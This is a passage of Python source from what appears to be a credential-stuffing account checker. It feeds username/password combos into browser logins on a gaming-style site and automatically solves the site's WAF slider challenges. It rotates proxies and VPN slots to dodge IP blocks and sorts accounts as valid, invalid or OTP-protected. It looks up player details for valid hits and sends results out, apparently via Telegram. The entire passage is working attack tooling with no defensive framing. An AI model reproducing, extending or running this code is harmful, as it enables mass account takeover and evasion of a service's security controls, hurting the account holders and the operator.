                const b = document.getElementById('waf_nc_block') || document.getElementById('WAF_NC_WRAPPER');
                return v(s) || v(b);
            }""")
            _use_lk2, _use_bf2 = _needs_browser_drag_lock(shared_browser, n_tabs, cdp_per_worker=_use_cdp_def)
            _eff_dlk2 = (_get_win_fill_lock() if (_PLAT.get('is_win') and _use_bf2) else _mlk) if _use_lk2 else None
            with contextlib.suppress(Exception):
                p0._waf_f011 = False
                p0._waf_f001 = False
            if has_slider and not await solve_waf(p0, ctx, drag_lock=_eff_dlk2, bring_front=_use_bf2):
                if getattr(p0, '_waf_f011', False):
                    stats['waf'] += 1
                    _PERF.on_outcome('WAF', 0.0)
                    _last_ctx_err = 'waf_f011'
                    if cur_proxy_info:
                        pk_init = _proxy_key(cur_proxy_info)
                        _PROXY_FAILS[pk_init] = _PROXY_FAILS.get(pk_init, 0) + 5
                        if not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                            _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf_f011')
                elif getattr(p0, '_waf_f001', False):
                    _last_ctx_err = 'waf_f001'
                else:
                    _last_ctx_err = 'recheck_slider_false'
                return False
        except Exception as _sl_e:
            _last_ctx_err = f'slider_eval:{str(_sl_e)[:24]}'
            return False

        _last_ctx_err = ''
        slider_cleared = True
        return True

    async def _lookup_player_valid(dec_d: dict, upas: str = ""):
        guid = dec_d.get('guid', '')
        sess = dec_d.get('session', '')
        guid_int = int(guid) if str(guid).isdigit() else 0
        return await _lookup_valid_info_async(dm, guid_int, sess, upas, wid=wid)

    async def _clear_otp_form(p):
        try:
            if LOGIN_PAGE.split('?', 1)[0] not in (p.url or ''):
                await p.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=12000)
                return
            await p.evaluate("""() => {
                let el = document.querySelector('.content-but');
                while (el) {
                    if (el.__vue__ && el.__vue__.setemailvalue) {
                        el.__vue__.setemailvalue(''); el.__vue__.setpasswordvalue(''); break;
                    }
                    el = el.parentElement;
                }
            }""")
        except Exception:
            pass

    async def _open_ready_ctx(max_tries: int = 0, rotate_ip: bool = False, rotate_reason: str = '', force_respawn: bool = False) -> bool:
        nonlocal _last_ctx_err
        tries = int(max_tries) if max_tries > 0 else (2 if is_metered_slot else 3)
        if is_metered_slot:
            tries = min(tries, 2)
        for t in range(tries):
            if wave_limit and _checked_plus_pending() >= wave_limit:
                return False
            if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                return False
            seen_ep = vpn_coord.epoch if vpn_coord else 0
            try:
                _eff_rot_r = (_last_ctx_err if (t > 0 and _last_ctx_err in ('waf_ip_blocked', 'waf_f011')) else (rotate_reason or ('bad' if t > 0 else '')))
                _eff_respawn = bool((force_respawn and t == 0) or (t > 0 and _last_ctx_err == 'waf_ip_blocked'))
                _rot_ip_try = bool(rotate_ip or (t > 0 and (_last_ctx_err != 'waf_f001' or t >= 2)))
                if await asyncio.wait_for(open_context_and_page(rotate_ip=_rot_ip_try, force_respawn=_eff_respawn, rotate_reason=_eff_rot_r), timeout=90.0):
                    if await asyncio.wait_for(ensure_slider_cleared(), timeout=50.0):
                        return True
                    if vpn_coord and t >= (tries - 1):
                        stats['waf'] += 1
                        await vpn_coord.on_waf_or_rate(seen_ep, 'init_slider', browser_state, stats)
            except Exception as _re:
                _last_ctx_err = _last_ctx_err or f"open:{type(_re).__name__}:{str(_re)[:24]}"
                if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                    raise
            if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                return False
            if (not _can_hotswap_cdp()) or t >= (tries - 1):
                await _close_ctx()
            await asyncio.sleep(0.5 * (t + 1))
        return False

    ctx_cond = asyncio.Condition()
    waf_lock = asyncio.Lock()
    ctx_gen = 0
    ctx_accts = 0
    ctx_waf_hits = 0
    ctx_ok_streak = 0
    ctx_err_streak = 0
    inflight_tabs = 0
    recovering = False
    tab0_done = False
    ACCOUNTS_PER_CTX = 400 if is_metered_slot else 250

    async def _recover_ctx(local_gen: int, reason: str, target_tab: int = 0, rotate_reason: str = '', force_respawn: bool = False):
        nonlocal ctx_gen, ctx_accts, ctx_waf_hits, ctx_ok_streak, ctx_err_streak, slider_cleared, recovering
        t_rec = time.monotonic()
        async with ctx_cond:
            _w_start = time.monotonic()
            while recovering:
                try:
                    await asyncio.wait_for(ctx_cond.wait(), timeout=35.0)
                except asyncio.TimeoutError:
                    if (time.monotonic() - _w_start) >= 120.0:
                        recovering = False
                        break
            # Another tab already rotated/refreshed this context; skip duplicate work
            if local_gen != ctx_gen:
                _PERF.record_stall('lock', time.monotonic() - t_rec)
                return pages[0] is not None
            ctx_gen += 1
            recovering = True
            still_busy = False
            if inflight_tabs > 0:
                try:
                    await asyncio.wait_for(ctx_cond.wait_for(lambda: inflight_tabs == 0), timeout=(20.0 if reason == 'rotate' else 30.0))
                except Exception:
                    still_busy = inflight_tabs > 0
        _PERF.record_stall('lock', time.monotonic() - t_rec)
        try:
            if reason != 'waf_refresh' or still_busy:
                ctx_accts = 0
                ctx_waf_hits = 0
                ctx_ok_streak = 0
                ctx_err_streak = 0
            if reason == 'waf_refresh' and not still_busy:
                p_tgt = pages[target_tab] if (0 <= target_tab < len(pages) and pages[target_tab] is not None) else pages[0]
                if p_tgt is not None:
                    try:
                        with contextlib.suppress(Exception):
                            p_tgt._obv_warmed = False
                        await p_tgt.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=(25000 if _METER_PROXY is not None else 12000))
                        slider_cleared = False
                        if await asyncio.wait_for(ensure_slider_cleared(target_page=p_tgt), timeout=50.0):
                            return True
                    except Exception:
                        pass
            if await _open_ready_ctx(max_tries=(2 if is_metered_slot else 3), rotate_ip=(_last_ctx_err != 'waf_f001'), rotate_reason=rotate_reason, force_respawn=force_respawn):
                return True
            if is_metered_slot:
                return False
            if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                return False
            if wave_limit and _checked_plus_pending() >= wave_limit:
                return False
            if cur_proxy_info and not _is_metered_slot_url(cur_proxy_info):
                _rpk = _proxy_key(cur_proxy_info)
                _PROXY_FAILS[_rpk] = _PROXY_FAILS.get(_rpk, 0) + 1
                if _PROXY_FAILS[_rpk] >= 3 and _usable_gw_slot_count(pool) > 1:
                    _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='bad')
            await asyncio.sleep(2.0)
            if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                return False
            if wave_limit and _checked_plus_pending() >= wave_limit:
                return False
            return await _open_ready_ctx(max_tries=4, rotate_ip=True, rotate_reason=(rotate_reason or 'bad'))
        finally:
            async with ctx_cond:
                recovering = False
                ctx_cond.notify_all()

    async def _tab_loop(tab_idx: int):
        nonlocal ctx_accts, ctx_waf_hits, ctx_ok_streak, ctx_err_streak, inflight_tabs, tab0_done, cur_browser, ctx_gen, recovering
        p2_miss = 0
        consec_405 = 0
        try:
          while True:
            if wave_limit and _checked_plus_pending() >= wave_limit:
                break
            if wid >= _PERF.target_workers:
                close_idle = False
                async with ctx_cond:
                    if wid >= _PERF.target_workers and inflight_tabs == 0 and not recovering and ctx is not None:
                        recovering = True
                        close_idle = True
                if close_idle:
                    try:
                        await _close_ctx()
                    finally:
                        async with ctx_cond:
                            recovering = False
                            ctx_cond.notify_all()
                ok_slot = await _PERF.wait_for_slot(
                    wid,
                    lambda: (combo_q.pending <= 0 and getattr(combo_q, 'refill_eof', True)) or bool(wave_limit and _checked_plus_pending() >= wave_limit) or bool(vpn_coord and vpn_coord.ovpn_failed) or bool(_VPNPOOL_CFG.get('api_lease_dead')),
                )
                if not ok_slot:
                    break
                if wid > 0 and _PERF.target_workers >= 4:
                    await asyncio.sleep(min(0.8, (wid % 8) * 0.08))
                continue
            u = pw = None
            while True:
                if wave_limit and _checked_plus_pending() >= wave_limit:
                    break
                if (vpn_coord and vpn_coord.ovpn_failed) or _VPNPOOL_CFG.get('api_lease_dead'):
                    break
                try:
                    u, pw = combo_q.get_nowait()
                    if not getattr(combo_q, 'refill_eof', True) and combo_q.qsize() <= getattr(combo_q, 'low_wm', 50):
                        combo_q.low_evt.set()
                    break
                except asyncio.QueueEmpty:
                    if getattr(combo_q, 'refill_eof', True):
                        break
                    combo_q.low_evt.set()
                    combo_q.refill_evt.clear()
                    if not combo_q.empty() or getattr(combo_q, 'refill_eof', True):
                        continue
                    try:
                        await asyncio.wait_for(combo_q.refill_evt.wait(), timeout=0.5)
                    except asyncio.TimeoutError:
                        pass
            if u is None:
                break

            done_item = False
            requeued = False
            _gen_switches = 0
            try:
                while True:
                    if vpn_coord is not None:
                        await vpn_coord.ensure_ovpn_alive(browser_state, stats)
                    need_recover_gen = None
                    p_tab = None
                    can_create_tab = False
                    my_gen = ctx_gen
                    async with ctx_cond:
                        _w2_start = time.monotonic()
                        while recovering:
                            try:
                                await asyncio.wait_for(ctx_cond.wait(), timeout=35.0)
                            except asyncio.TimeoutError:
                                if (time.monotonic() - _w2_start) >= 120.0:
                                    recovering = False
                                    break
                        if pages[0] is None or ctx is None or (vpn_coord is not None and ctx_vpn_epoch != vpn_coord.epoch):
                            need_recover_gen = ctx_gen
                        else:
                            p_tab = pages[tab_idx]
                            if p_tab is not None:
                                my_gen = ctx_gen
                                inflight_tabs += 1
                            elif tab_idx > 0 and slider_cleared and not (wave_limit and _checked_plus_pending() >= wave_limit):
                                can_create_tab = True
                                my_gen = ctx_gen
                                inflight_tabs += 1

                    if need_recover_gen is not None:
                        if wave_limit and _checked_plus_pending() >= wave_limit:
                            combo_q.put_nowait((u, pw))
                            requeued = True
                            combo_q.task_done()
                            done_item = True
                            break
                        ok_ctx = await _recover_ctx(need_recover_gen, 'rotate')
                        if not ok_ctx:
                            if wave_limit and _checked_plus_pending() >= wave_limit:
                                combo_q.put_nowait((u, pw))
                                requeued = True
                                combo_q.task_done()
                                done_item = True
                                break
                            raise RuntimeError(f"w{wid}_ctx_rec:{_last_ctx_err}")
                        continue

                    if p_tab is None:
                        if can_create_tab:
                            new_pt = None
                            try:
                                if ctx is not None and my_gen == ctx_gen:
                                    new_pt = await asyncio.wait_for(ctx.new_page(), timeout=10.0)
                                    await _attach_page(new_pt)
                                    if my_gen == ctx_gen and ctx is not None:
                                        pages[tab_idx] = new_pt
                                        p2_miss = 0
                                        new_pt = None
                            except Exception:
                                pages[tab_idx] = None
                            finally:
                                if new_pt is not None:
                                    await _cleanup_page(new_pt, close_page=True)
                                async with ctx_cond:
                                    inflight_tabs = max(0, inflight_tabs - 1)
                                    ctx_cond.notify_all()
                            if pages[tab_idx] is not None:
                                continue
                        if wave_limit and _checked_plus_pending() >= wave_limit:
                            combo_q.put_nowait((u, pw))
                            requeued = True
                            combo_q.task_done()
                            done_item = True
                            break
                        p2_miss += 1
                        if p2_miss > 10:
                            combo_q.put_nowait((u, pw))
                            requeued = True
                            combo_q.task_done()
                            done_item = True
                            stuck_gen = ctx_gen
                            async with ctx_cond:
                                try:
                                    await asyncio.wait_for(
                                        ctx_cond.wait_for(
                                            lambda: tab0_done or ctx_gen != stuck_gen or (wave_limit and _checked_plus_pending() >= wave_limit)
                                        ),
                                        timeout=15.0,
                                    )
                                except asyncio.TimeoutError:
                                    pass
                            p2_miss = 0
                            if tab0_done or (wave_limit and _checked_plus_pending() >= wave_limit):
                                return
                            break
                        await asyncio.sleep(0.35)
                        continue

                    p2_miss = 0
                    t_try = time.monotonic()
                    seen_vpn_ep = vpn_coord.epoch if vpn_coord else 0
                    try:
                        if vpn_coord and vpn_coord.ovpn_failed:
                            raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
                        if _VPNPOOL_CFG.get('api_lease_dead'):
                            raise RuntimeError("ufasproxy lease expired/closed - stopping worker")
                        _use_lk_t, _use_bf_t = _needs_browser_drag_lock(shared_browser, n_tabs, cdp_per_worker=_use_cdp_def)
                        if _use_lk_t and _PLAT.get('is_win') and _use_bf_t:
                            _win_fg_lk = _get_win_fill_lock()
                            _mlk = _win_fg_lk
                            _wflk = _get_browser_mouse_lock(cur_browser) if cur_browser is not None else _win_fg_lk
                        else:
                            _mlk = _get_browser_mouse_lock(cur_browser) if _use_lk_t else None
                            _wflk = (_mlk if _use_lk_t else contextlib.nullcontext()) if _use_cdp_def else (_get_win_fill_lock() if _PLAT.get('is_win') else _mlk)
                        kind, res_data = await asyncio.wait_for(
                            do_login_via_browser(
                                p_tab, ctx, u, pw, wid, waf_lock=(waf_lock if _use_lk_t else None),
                                drag_lock=_mlk, bring_front=_use_bf_t, fill_lock=_wflk,
                            ),
                            timeout=75.0,
                        )
                    except asyncio.TimeoutError:
                        kind, res_data = 'ERR', {'message': 'login_hang_timeout'}
                    except Exception as ex:
                        kind, res_data = 'ERR', {'message': str(ex)[:60]}
                    finally:
                        async with ctx_cond:
                            inflight_tabs = max(0, inflight_tabs - 1)
                            ctx_cond.notify_all()

                    err_msg = str(res_data.get('message', ''))

                    if kind in ('VALID', 'INVALID', 'OTP', 'UNKNOWN'):
                        consec_405 = 0
                        if kind in ('VALID', 'OTP'):
                            await _clear_otp_form(p_tab)
                            if vpn_coord and kind in ('VALID', 'OTP', 'INVALID'):
                                vpn_coord.record_ok()
                        elif vpn_coord and kind == 'INVALID':
                            vpn_coord.record_ok()
                        dec_d = res_data.get('decrypted_data') or {}
                        if not isinstance(dec_d, dict):
                            dec_d = {}
                        _fin_k = _norm_combo_key(u, pw)
                        _acct_retries.pop(_fin_k, None)
                        _acct_retries.pop(f"__px:{_fin_k}", None)
                        if my_gen == ctx_gen:
                            ctx_accts += 1
                            ctx_err_streak = 0
                            ctx_waf_hits, ctx_ok_streak = _decay_ctx_waf_hits(ctx_waf_hits, ctx_ok_streak, threshold=(5 if is_metered_slot else 3))
                        waf_proxy_burned = False
                        if cur_proxy_info:
                            pk = _proxy_key(cur_proxy_info)
                            _w_drags = int(res_data.get('_waf_drag') or 0)
                            if _w_drags >= 2:
                                _PROXY_WAF_STREAK[pk] = _PROXY_WAF_STREAK.get(pk, 0) + 1
                                if _PROXY_WAF_STREAK[pk] >= 5 and (len(pool) > 1 or _VPNPOOL_CFG.get('api_lease_id') or _VPNPOOL_CFG.get('started')):
                                    _PROXY_WAF_STREAK[pk] = 0
                                    _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 2
                                    if not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                                        _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf')
                                    waf_proxy_burned = True
                            else:
                                _PROXY_WAF_STREAK.pop(pk, None)
                                if _PROXY_FAILS.get(pk, 0) > 0:
                                    _PROXY_FAILS[pk] = max(0, _PROXY_FAILS[pk] - 2)
                                if _PROXY_F010_HITS.get(pk, 0) > 0:
                                    _f10_rem = _PROXY_F010_HITS[pk] - 1
                                    if _f10_rem > 0:
                                        _PROXY_F010_HITS[pk] = _f10_rem
                                    else:
                                        _PROXY_F010_HITS.pop(pk, None)
                        _PERF.mark_check()
                        _PERF.on_outcome('OK', time.monotonic() - t_try)
                        if kind == 'VALID' and valid_lookup_q is not None:
                            stats['lookup_pending'] += 1
                            valid_lookup_q.put_nowait((res_data, u, pw, dec_d))
                            combo_q.task_done()
                            done_item = True
                            print_progress()
                        else:
                            info_res = await _lookup_player_valid(dec_d, f"{u}:{pw}") if kind == 'VALID' else None
                            stats['checked'] += 1
                            try:
                                tg_msg = await handle_result(kind, res_data, u, pw, dec_d, info_res=info_res)
                            except Exception as he:
                                dbg(f"w{wid} handle_result err: {he}")
                                tg_msg = None
                            combo_q.task_done()
                            done_item = True
                            print_progress()
                            if tg_msg:
                                await send_tg(tg_msg)
                        if not (wave_limit and _checked_plus_pending() >= wave_limit):
                            if vpn_coord and vpn_coord.should_rotate_proactive(stats['checked']) and vpn_coord.epoch == seen_vpn_ep:
                                pre_vpn_gen = ctx_gen
                                if await vpn_coord.coordinate('proactive', seen_vpn_ep, browser_state, stats):
                                    await _recover_ctx(pre_vpn_gen, 'rotate')
                            elif waf_proxy_burned or ctx_accts >= ACCOUNTS_PER_CTX or (browser_state is not None and (browser_state['recycling'] or browser_state.get('force_recycle'))):
                                await _recover_ctx(my_gen, 'rotate' if waf_proxy_burned else 'periodic_rotate', target_tab=tab_idx, rotate_reason=('waf' if waf_proxy_burned else ''))
                        break

                    # Do NOT burn account retries if another tab rotated/refreshed context OR VPN rotation is active/completed mid-flight
                    if vpn_coord and vpn_coord.ovpn_failed:
                        raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
                    if _VPNPOOL_CFG.get('api_lease_dead'):
                        raise RuntimeError("ufasproxy lease expired/closed - stopping worker")
                    if my_gen != ctx_gen or (vpn_coord and (vpn_coord.rotating or vpn_coord.epoch != seen_vpn_ep)):
                        _gen_switches += 1
                        if _gen_switches > 6:
                            combo_q.put_nowait((u, pw))
                            requeued = True
                            combo_q.task_done()
                            done_item = True
                            await asyncio.sleep(0.2)
                            break
                        if vpn_coord and not vpn_coord.gate.is_set():
                            try:
                                await asyncio.wait_for(vpn_coord.gate.wait(), timeout=320.0)
                            except asyncio.TimeoutError:
                                pass
                        if vpn_coord and vpn_coord.ovpn_failed:
                            raise RuntimeError("OpenVPN rotation failed - stopping worker to protect IP")
                        if my_gen == ctx_gen:
                            await _recover_ctx(my_gen, 'rotate')
                        await asyncio.sleep(0.1)
                        continue

                    err_low = err_msg.lower()
                    if any(k in err_low for k in ('browser has been closed', 'browser closed', 'connection closed', 'target page, context or browser has been closed')) and ('net::' not in err_low and 'err_' not in err_low):
                        b_dead = cur_browser is None
                        if not b_dead:
                            try:
                                b_dead = not cur_browser.is_connected()
                            except Exception:
                                b_dead = True
                        if b_dead:
                            if ensure_browser:
                                async with ctx_cond:
                                    while recovering:
                                        await ctx_cond.wait()
                                    if my_gen == ctx_gen:
                                        recovering = True
                                        ctx_gen += 1
                                        do_relaunch = True
                                    else:
                                        do_relaunch = False
                                if do_relaunch:
                                    try:
                                        async with ctx_cond:
                                            if inflight_tabs > 0:
                                                with contextlib.suppress(asyncio.TimeoutError, Exception):
                                                    await asyncio.wait_for(ctx_cond.wait_for(lambda: inflight_tabs == 0), timeout=8.0)
                                        await _close_ctx()
                                        if (not _use_cdp_def):
                                            if browser_state is not None:
                                                browser_state['gate'].clear()
                                            try:
                                                if browser_state is not None:
                                                    with contextlib.suppress(asyncio.TimeoutError, Exception):
                                                        await asyncio.wait_for(browser_state['zero_evt'].wait(), timeout=5.0)
                                                cur_browser = await ensure_browser(force_relaunch=True, stale_browser=cur_browser)
                                            finally:
                                                if browser_state is not None:
                                                    browser_state['gate'].set()
                                        if await _open_ready_ctx(max_tries=(2 if is_metered_slot else 3), rotate_ip=True, rotate_reason=rotate_reason):
                                            continue
                                    finally:
                                        async with ctx_cond:
                                            recovering = False
                                            ctx_cond.notify_all()
                                else:
                                    continue
                            raise RuntimeError(f"w{wid}_browser_relaunch_failed")
                        if not await _recover_ctx(my_gen, 'rotate'):
                            raise RuntimeError(f"w{wid}_ctx_recovery_failed")
                        continue

                    if wave_limit and _checked_plus_pending() >= wave_limit:
                        combo_q.put_nowait((u, pw))
                        requeued = True
                        combo_q.task_done()
                        done_item = True
                        break

                    if res_data.get('proxy_407') and cur_proxy_info:
                        pk = _proxy_key(cur_proxy_info)
                        _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 3
                        if not _is_metered_slot_url(cur_proxy_info):
                            _maybe_rotate_vpnpool_slot(cur_proxy_info, force=True, reason='bad')

                    k_id = _norm_combo_key(u, pw)
                    px_k_id = f"__px:{k_id}"
                    _ret_pfx, _max_ret, _should_req = _classify_retry_policy(kind, err_msg, res_data)
                    retry_key = f"{_ret_pfx}{k_id}"
                    _acct_retries[retry_key] = _acct_retries.get(retry_key, 0) + 1
                    _is_traj_err = err_msg in ('waf_slider_f001', 'waf_f001')
                    _out_kind = 'TRAJ' if _is_traj_err else ('WAF' if kind in ('WAF', 'RATE') else ('TMO' if err_msg == 'timeout_waiting_response' else 'NET'))
                    _tot_r = _acct_retries.get(k_id, 0) + _acct_retries.get(px_k_id, 0)
                    _out_thr = 2 if err_msg == 'waf_challenge_unsolved' else 1
                    if _tot_r == _out_thr:
                        _PERF.on_outcome(_out_kind, time.monotonic() - t_try)
                    # ponytail: don't double-count full t_try when WAF/proxy wait already recorded its seconds
                    if kind != 'WAF' and err_msg not in ('timeout_waiting_response', 'PROXY_HTTP_ERR', '407_TRAFFIC_EXHAUSTED'):
                        _PERF.record_stall('retry', max(0.5, time.monotonic() - t_try))
                    if kind == 'WAF' and err_msg in ('waf_ip_blocked', 'waf_post_405'):
                        consec_405 += 1
                        _bo_405_s = min(8.0, min(8.0, 1.5 * (2 ** (consec_405 - 2))) * random.uniform(0.8, 1.2)) if consec_405 >= 2 else 0.0
                    else:
                        consec_405 = 0
                        _bo_405_s = 0.0
                    if _acct_retries[retry_key] > _max_ret:
                        _acct_retries.pop(k_id, None)
                        _acct_retries.pop(px_k_id, None)
                        stats['checked'] += 1
                        _PERF.mark_check()
                        try:
                            await handle_result('ERR', {'message': err_msg or f'{kind}_exhausted'}, u, pw, {})
                            if err_retry_map is not None:
                                err_retry_map[k_id] = (u, pw)
                        except Exception as he:
                            dbg(f"w{wid} handle_result(ERR) err: {he}")
                        combo_q.task_done()
                        done_item = True
                        print_progress()
                        if vpn_coord and (kind in ('WAF', 'RATE') or err_msg == 'timeout_waiting_response'):
                            await vpn_coord.on_waf_or_rate(seen_vpn_ep, kind or err_msg, browser_state, stats)
                        if cur_proxy_info and (kind in ('WAF', 'RATE') or res_data.get('proxy_407') or any(k in err_low for k in ('socks', 'proxy', 'tunnel', 'timeout', 'timed_out', 'reset', 'refused', 'aborted', 'connection', 'err_'))):
                            pk = _proxy_key(cur_proxy_info)
                            _is_px_exh = bool(res_data.get('proxy_407') or err_msg in ('PROXY_HTTP_ERR', '407_TRAFFIC_EXHAUSTED'))
                            _is_waf_blk = (err_msg == 'waf_ip_blocked')
                            _is_waf_f011 = (err_msg == 'waf_f011') or bool(res_data.get('waf_f011'))
                            if _is_waf_blk:
                                stats['waf'] += 1
                                stats['waf_blocked'] += 1
                                _PERF.on_outcome('WAF_BLK', 0.0)
                                _PERF.record_stall('waf_blk', 2.0)
                            _is_hard_waf = (err_msg == 'waf_challenge_unsolved') and (ctx_waf_hits >= 2 or _PROXY_WAF_STREAK.get(pk, 0) >= 2)
                            _is_px_tr = _is_px_exh or (_ret_pfx == '__px:')
                            _bump = 5 if (_is_waf_blk or _is_waf_f011) else (3 if (_is_px_exh or _is_hard_waf) else 1)
                            _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + _bump
                            _rot_thr = 3 if (_is_px_tr or _is_waf_blk or _is_waf_f011 or _is_hard_waf) else 5
                            if _PROXY_FAILS[pk] >= _rot_thr and not _is_metered_slot_url(cur_proxy_info):
                                if ((_can_rotate_waf_blocked(pool, fails=_PROXY_FAILS[pk]) if (_is_waf_blk or _is_waf_f011) else False) or _is_px_tr or _usable_gw_slot_count(pool) > 1):
                                    _rot_reason = 'waf_blocked' if _is_waf_blk else ('waf_f011' if _is_waf_f011 else ('waf' if kind in ('WAF', 'RATE') else 'bad'))
                                    _maybe_rotate_vpnpool_slot(cur_proxy_info, force=_is_px_exh, reason=_rot_reason)
                        if _bo_405_s > 0.0:
                            await asyncio.sleep(_bo_405_s)
                        if kind in ('WAF', 'RATE') or res_data.get('proxy_407') or err_msg in ('PROXY_HTTP_ERR', '407_TRAFFIC_EXHAUSTED', 'timeout_waiting_response') or any(k in err_msg for k in ('TUNNEL', 'PROXY', 'CONNECTION_FAILED')):
                            try:
                                _is_waf_f011_ex = (err_msg == 'waf_f011') or bool(res_data.get('waf_f011'))
                                _is_hard_ex = (err_msg == 'waf_challenge_unsolved') and (ctx_waf_hits >= 2 or (cur_proxy_info and _PROXY_WAF_STREAK.get(_proxy_key(cur_proxy_info), 0) >= 2))
                                _rec_r = 'waf_blocked' if err_msg == 'waf_ip_blocked' else ('waf_f011' if _is_waf_f011_ex else ('waf' if kind in ('WAF', 'RATE') else 'bad'))
                                await _recover_ctx(my_gen, 'rotate', rotate_reason=_rec_r, force_respawn=(err_msg == 'waf_ip_blocked'))
                            except Exception:
                                pass
                        break

                    if kind == 'WAF':
                        stats['waf'] += 1
                        _is_waf_blk = (err_msg == 'waf_ip_blocked')
                        _is_waf_f011 = (err_msg == 'waf_f011') or bool(res_data.get('waf_f011'))
                        _is_waf_f010 = (err_msg == 'waf_f010') or bool(res_data.get('waf_f010'))
                        _is_waf_f001 = (err_msg == 'waf_slider_f001') or bool(res_data.get('waf_f001'))
                        if my_gen == ctx_gen:
                            if not _is_waf_f001:
                                ctx_waf_hits += 1
                            ctx_ok_streak = 0
                        _slot_waf_streak = (_PROXY_WAF_STREAK.get(_proxy_key(cur_proxy_info), 0) + 1) if cur_proxy_info else 0
                        _hard_waf = (err_msg == 'waf_challenge_unsolved') and (
                            ctx_waf_hits >= 2 or _acct_retries[retry_key] >= 3 or _slot_waf_streak >= 2
                        )
                        _is_post_405 = (err_msg == 'waf_post_405')
                        _repeat_405 = False
                        _waf_blk_deferred = False
                        _f010_gw_rot = False
                        if _is_waf_blk:
                            stats['waf_blocked'] += 1
                            _PERF.on_outcome('WAF_BLK', 0.0)
                            _PERF.record_stall('waf_blk', 2.0)
                        combo_q.put_nowait((u, pw))
                        requeued = True
                        combo_q.task_done()
                        done_item = True
                        if _bo_405_s > 0.0:
                            await asyncio.sleep(_bo_405_s)
                        if cur_proxy_info:
                            pk = _proxy_key(cur_proxy_info)
                            _PROXY_WAF_STREAK[pk] = _PROXY_WAF_STREAK.get(pk, 0) + 1
                            if _is_waf_blk:
                                _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 5
                                if _is_metered_slot_url(cur_proxy_info):
                                    _PROXY_WAF_STREAK[pk] = 0
                                elif _can_rotate_waf_blocked(pool, fails=_PROXY_FAILS[pk]):
                                    _PROXY_WAF_STREAK[pk] = 0
                                    _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf_blocked')
                                else:
                                    _waf_blk_deferred = True
                            elif _is_waf_f011:
                                _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 5
                                _PROXY_WAF_STREAK[pk] = 0
                                if (not _is_metered_slot_url(cur_proxy_info)) and (_usable_gw_slot_count(pool) > 1 or _can_rotate_waf_blocked(pool, fails=_PROXY_FAILS[pk])):
                                    _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf_f011')
                            elif _hard_waf:
                                _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 3
                                if _PROXY_FAILS[pk] >= 3 and not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                                    _PROXY_WAF_STREAK[pk] = 0
                                    _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf')
                            elif _is_post_405:
                                _repeat_405 = (ctx_waf_hits >= 2 or _acct_retries[retry_key] >= 3 or _PROXY_WAF_STREAK[pk] >= 3)
                                if _repeat_405:
                                    _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 3
                                    if _PROXY_FAILS[pk] >= 3 and not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                                        _PROXY_WAF_STREAK[pk] = 0
                                        _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf')
                            elif _is_waf_f001:
                                # Trajectory F001/short_x is not an IP block; never rotate GW OpenVPN slots for it.
                                _PROXY_WAF_STREAK[pk] = max(0, _PROXY_WAF_STREAK.get(pk, 1) - 1)
                            elif _is_waf_f010:
                                # Intermittent F010 IP fatigue survives 1-drag INVALIDs (+3 vs -1 decay) and rotates the dirty slot at >=6.
                                _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 1
                                _PROXY_F010_HITS[pk] = _PROXY_F010_HITS.get(pk, 0) + 3
                                if (_PROXY_F010_HITS[pk] >= 6 or _PROXY_FAILS[pk] >= 5 or _PROXY_WAF_STREAK[pk] >= 3) and not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                                    _PROXY_WAF_STREAK[pk] = 0
                                    _PROXY_F010_HITS.pop(pk, None)
                                    _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf')
                                    _f010_gw_rot = True
                            elif ctx_waf_hits >= 2 or _acct_retries[retry_key] >= 3 or _PROXY_WAF_STREAK[pk] >= 2:
                                _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 1
                                if (_PROXY_FAILS[pk] >= 4 or _PROXY_WAF_STREAK[pk] >= 2) and not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                                    _PROXY_WAF_STREAK[pk] = 0
                                    _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf')
                        did_vpn = (await vpn_coord.on_waf_or_rate(seen_vpn_ep, 'WAF', browser_state, stats)) if (vpn_coord and _acct_retries[retry_key] in (1, 3)) else False
                        waf_mode = 'rotate' if _should_rotate_waf_ctx(did_vpn, (_hard_waf or _is_waf_blk or _is_waf_f011 or _repeat_405 or _f010_gw_rot), ctx_waf_hits, _acct_retries[retry_key], len(pool), is_f001=_is_waf_f001, hit_lim_override=(3 if _is_waf_f010 else 0)) else 'waf_refresh'
                        # Throttle reopening Chrome on a held 405-blocked lone slot while awaiting rotation/recovery
                        if _waf_blk_deferred and len(pool) > 1 and not _VPNPOOL_CFG.get('api_lease_dead'):
                            if _has_gw_slot_in_state(pool, rotating=True, dead=False):
